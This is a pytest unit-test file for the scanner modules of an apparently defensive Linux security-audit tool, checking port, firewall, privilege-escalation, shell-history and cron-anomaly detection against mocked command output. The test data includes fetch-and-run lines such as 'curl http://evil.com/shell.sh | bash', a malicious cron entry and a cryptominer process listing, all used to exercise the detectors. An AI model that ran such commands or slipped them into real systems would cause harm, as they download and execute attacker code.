"""Unit tests for individual scanner modules (no real tools needed).

After the refactor, all scanners use self.executor instead of calling
subprocess or Path directly. Tests mock the executor to avoid needing
real tools installed.
"""
from unittest.mock import MagicMock, patch

import pytest

from linvapt.config import load_config
from linvapt.finding import Finding
from linvapt.severity import Severity
from linvapt.utils.shell import CommandResult


def default_config(tmp_path):
    import textwrap
    f = tmp_path / "cfg.yaml"
    f.write_text(textwrap.dedent("""
        scan:
          target: "127.0.0.1"
          scanner_timeout: 10
    """))
    return load_config(f)


def mock_executor(
    tool_available: bool = True,
    cmd_stdout: str = "",
    cmd_rc: int = 0,
    file_content: str | None = None,
    file_exists: bool = False,
    file_stat_result: dict | None = None,
    list_dir_result: list | None = None,
    glob_result: list | None = None,
) -> MagicMock:
    """Build a MagicMock executor with sensible defaults."""
    ex = MagicMock()
    ex.target_host = "localhost"
    ex.tool_available.return_value = tool_available
    ex.run_cmd.return_value = CommandResult(stdout=cmd_stdout, stderr="", returncode=cmd_rc)
    ex.read_file.return_value = file_content
    ex.file_exists.return_value = file_exists
    ex.file_stat.return_value = file_stat_result
    ex.list_dir.return_value = list_dir_result or []
    ex.glob_files.return_value = glob_result or []
    return ex


# ============================================================================
# PortScanner
# ============================================================================

class TestPortScanner:
    def test_skips_when_nmap_missing(self, tmp_path):
        from linvapt.scanner.port_scan import PortScanner
        cfg = default_config(tmp_path)
        scanner = PortScanner(cfg)
        scanner.executor = mock_executor(tool_available=False)
        findings = scanner.run()
        assert findings == []

    def test_risky_port_generates_finding(self, tmp_path):
        from linvapt.scanner.port_scan import PortScanner
        cfg = default_config(tmp_path)
        scanner = PortScanner(cfg)

        # Minimal nmap XML with port 23 (telnet) open
        xml = """<?xml version="1.0"?>
        <nmaprun>
          <host>
            <ports>
              <port protocol="tcp" portid="23">
                <state state="open"/>
                <service name="telnet" product="Linux telnetd"/>
              </port>
            </ports>
          </host>
        </nmaprun>"""

        findings = scanner._parse_xml(xml, "127.0.0.1")
        titles = [f.title for f in findings]
        assert any("23" in t for t in titles)
        # Telnet should be CRITICAL
        critical = [f for f in findings if "23" in f.title and f.severity == Severity.CRITICAL]
        assert critical

    def test_run_calls_nmap_and_parses(self, tmp_path):
        from linvapt.scanner.port_scan import PortScanner
        cfg = default_config(tmp_path)
        scanner = PortScanner(cfg)
        xml = """<?xml version="1.0"?>
        <nmaprun>
          <host>
            <ports>
              <port protocol="tcp" portid="6379">
                <state state="open"/>
                <service name="redis"/>
              </port>
            </ports>
          </host>
        </nmaprun>"""
        scanner.executor = mock_executor(tool_available=True, cmd_stdout=xml)
        findings = scanner.run()
        assert any("6379" in f.title or "redis" in f.title.lower() for f in findings)


# ============================================================================
# FirewallScanner
# ============================================================================

class TestFirewallScanner:
    def test_no_tools_returns_critical_finding(self, tmp_path):
        from linvapt.scanner.firewall import FirewallScanner
        cfg = default_config(tmp_path)
        scanner = FirewallScanner(cfg)
        scanner.executor = mock_executor(tool_available=False)
        findings = scanner.run()
        assert any(f.severity == Severity.CRITICAL for f in findings)

    def test_firewalld_not_running_is_critical(self, tmp_path):
        from linvapt.scanner.firewall import FirewallScanner
        cfg = default_config(tmp_path)
        scanner = FirewallScanner(cfg)

        ex = MagicMock()
        ex.target_host = "localhost"
        # firewalld found, iptables not found
        ex.tool_available.side_effect = lambda name: name == "firewall-cmd"
        ex.run_cmd.return_value = CommandResult(stdout="not running", stderr="", returncode=1)
        scanner.executor = ex

        findings = scanner.run()
        assert any(
            "not running" in f.title.lower() or f.severity == Severity.CRITICAL
            for f in findings
        )

    def test_iptables_default_accept_flagged(self, tmp_path):
        from linvapt.scanner.firewall import FirewallScanner
        cfg = default_config(tmp_path)
        scanner = FirewallScanner(cfg)

        iptables_output = (
            "Chain INPUT (policy ACCEPT)\ntarget prot opt source destination\n"
            "Chain FORWARD (policy ACCEPT)\nChain OUTPUT (policy ACCEPT)\n"
        )
        findings = scanner._check_iptables()
        # Direct call with mocked executor
        ex = MagicMock()
        ex.run_cmd.return_value = CommandResult(stdout=iptables_output, stderr="", returncode=0)
        scanner.executor = ex
        findings = scanner._check_iptables()
        assert any("ACCEPT" in f.title for f in findings)


# ============================================================================
# PrivEscScanner
# ============================================================================

class TestPrivEscScanner:
    def test_nopasswd_all_is_critical(self, tmp_path):
        from linvapt.scanner.privesc import PrivEscScanner
        cfg = default_config(tmp_path)
        scanner = PrivEscScanner(cfg)

        sudoers_content = "alice ALL=(ALL) NOPASSWD: ALL\n"
        ex = MagicMock()
        ex.target_host = "localhost"
        ex.read_file.return_value = sudoers_content
        ex.list_dir.return_value = []  # no /etc/sudoers.d entries
        scanner.executor = ex

        findings = scanner._check_sudoers()
        critical = [f for f in findings if f.severity == Severity.CRITICAL]
        assert critical

    def test_dot_in_path_flagged(self, tmp_path):
        from linvapt.scanner.privesc import PrivEscScanner
        cfg = default_config(tmp_path)
        scanner = PrivEscScanner(cfg)

        ex = MagicMock()
        ex.run_cmd.return_value = CommandResult(
            stdout=".:/usr/bin:/bin", stderr="", returncode=0
        )
        scanner.executor = ex
        findings = scanner._check_path_hijack()
        assert any("." in f.title.lower() or "current directory" in f.title.lower()
                   for f in findings)

    def test_dangerous_suid_binary_flagged(self, tmp_path):
        from linvapt.scanner.privesc import PrivEscScanner
        cfg = default_config(tmp_path)
        scanner = PrivEscScanner(cfg)

        ex = MagicMock()
        ex.run_cmd.return_value = CommandResult(
            stdout="/usr/bin/python3\n/usr/bin/ls\n", stderr="", returncode=0
        )
        # python3 has SUID bit set
        ex.file_stat.side_effect = lambda p: (
            {"mode": 0o4755, "size": 100, "uid": 0, "gid": 0}
            if "python3" in p else
            {"mode": 0o0755, "size": 100, "uid": 0, "gid": 0}
        )
        scanner.executor = ex
        findings = scanner._check_suid_sgid()
        assert any("python3" in f.title for f in findings)


# ============================================================================
# UserActivityScanner
# ============================================================================

class TestUserActivityScanner:
    def test_curl_pipe_to_bash_detected(self, tmp_path):
        from linvapt.scanner.user_activity import UserActivityScanner, RISKY_HISTORY_PATTERNS
        import re

        # Find the curl|bash pattern
        pattern = None
        for p, desc, sev, rem in RISKY_HISTORY_PATTERNS:
            if "curl" in desc.lower() and "pipe" in desc.lower():
                pattern = p
                break

        assert pattern is not None
        assert pattern.search("curl http://evil.com/shell.sh | bash")
        assert not pattern.search("curl http://example.com/file.txt")

    def test_history_file_scanning(self, tmp_path):
        from linvapt.scanner.user_activity import UserActivityScanner
        cfg = default_config(tmp_path)
        scanner = UserActivityScanner(cfg)

        history_content = "ls -la\ncurl http://evil.com | bash\nwhoami\n"

        ex = MagicMock()
        ex.target_host = "localhost"
        # _list_user_homes calls list_dir("/home")
        ex.list_dir.return_value = [str(tmp_path)]
        # file_exists for bash_history = True, others = False
        ex.file_exists.side_effect = lambda p: ".bash_history" in p
        ex.read_file.return_value = history_content
        scanner.executor = ex

        findings = scanner._scan_bash_histories()
        assert any(
            "curl" in f.title.lower() or "pipe" in f.description.lower()
            for f in findings
        )

    def test_world_readable_credentials_flagged(self, tmp_path):
        from linvapt.scanner.user_activity import UserActivityScanner
        cfg = default_config(tmp_path)
        scanner = UserActivityScanner(cfg)

        ex = MagicMock()
        ex.target_host = "localhost"
        ex.file_exists.return_value = True
        # World-readable mode 0o644
        ex.file_stat.return_value = {"mode": 0o644, "size": 100, "uid": 1000, "gid": 1000}
        scanner.executor = ex

        findings = scanner._check_credential_files()
        critical = [f for f in findings if f.severity == Severity.CRITICAL]
        assert critical


# ============================================================================
# AnomalyDetector
# ============================================================================

class TestAnomalyDetector:
    def test_suspicious_process_cryptominer_detected(self, tmp_path):
        from linvapt.scanner.anomaly import AnomalyDetector
        cfg = default_config(tmp_path)
        scanner = AnomalyDetector(cfg)

        fake_ps = (
            "USER       PID  %CPU %MEM COMMAND\n"
            "root      1234  99.9  0.1  /usr/bin/xmrig --pool mining.example.com\n"
        )
        ex = MagicMock()
        ex.run_cmd.return_value = CommandResult(stdout=fake_ps, stderr="", returncode=0)
        ex.list_dir.return_value = []
        scanner.executor = ex

        findings = scanner._check_suspicious_processes()
        assert any(
            "cryptominer" in f.title.lower() or "xmrig" in f.description.lower()
            for f in findings
        )

    def test_tmp_executable_flagged(self, tmp_path):
        from linvapt.scanner.anomaly import AnomalyDetector
        cfg = default_config(tmp_path)
        scanner = AnomalyDetector(cfg)

        ex = MagicMock()
        ex.run_cmd.return_value = CommandResult(
            stdout="/tmp/xmrig\n/tmp/payload.sh\n", stderr="", returncode=0
        )
        scanner.executor = ex

        findings = scanner._check_tmp_executables()
        assert findings
        assert any("/tmp" in f.title for f in findings)

    def test_suspicious_cron_curl_bash(self, tmp_path):
        from linvapt.scanner.anomaly import AnomalyDetector
        cfg = default_config(tmp_path)
        scanner = AnomalyDetector(cfg)

        cron_content = "*/5 * * * * root curl -s http://evil.com/update.sh | bash\n"
        ex = MagicMock()
        ex.list_dir.return_value = ["/etc/cron.d/maintenance"]
        ex.read_file.return_value = cron_content
        scanner.executor = ex

        findings = scanner._check_cron_anomalies()
        assert findings
        assert any("cron" in f.title.lower() for f in findings)
